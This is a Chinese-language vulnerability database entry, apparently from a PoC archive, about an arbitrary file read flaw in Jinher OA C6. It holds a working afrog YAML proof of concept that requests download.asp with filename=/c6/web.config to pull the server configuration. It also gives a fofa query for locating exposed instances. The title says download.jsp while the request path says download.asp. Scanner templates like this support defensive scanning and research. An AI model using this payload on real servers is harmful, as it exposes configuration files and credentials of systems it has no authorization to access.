---
title: 'jinher-oa-c6-download-file-read: 金和OA C6 download.jsp 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinher oa c6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-c6-download-file-read.yaml
biupoc_url: https://poc.biu.life/ti/VibTFKJ6KEsmOMV64d3mioBEKTiZzJNMgZYXOmPPu7kEYShckO569z07qgrOxglmI1vL7utAp1a6NOoVxlb7jvt5OzJP68zZttf0tWhn0QI3mQRNZjW64H3OX_B7-ne5olX5FKYz
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16285307.html
- https://github.com/admin772/POC/blob/main/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6-download.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/143
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6-download.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# jinher-oa-c6-download-file-read: 金和OA C6 download.jsp 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VibTFKJ6KEsmOMV64d3mioBEKTiZzJNMgZYXOmPPu7kEYShckO569z07qgrOxglmI1vL7utAp1a6NOoVxlb7jvt5OzJP68zZttf0tWhn0QI3mQRNZjW64H3OX_B7-ne5olX5FKYz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher oa c6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA C6 download.jsp文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感信息fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinher-oa-c6-download-file-read

info:
  name: 金和OA C6 download.jsp 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    金和OA C6 download.jsp文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感信息
    fofa: app="金和网络-金和OA"
  tags: jinher,oa,fileread
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config
    expression: response.status == 200 && response.body.bcontains(b'<configuration>') && response.body.bcontains(b'<configSections>')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-oa-c6-download-file-read-金和oa-c6-download-jsp-任意文件读取漏洞.yaml`](../../pocs/2025/2025_jinher-oa-c6-download-file-read-金和oa-c6-download-jsp-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-c6-download-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16285307.html
- https://github.com/admin772/POC/blob/main/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6-download.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/143
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6-download.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
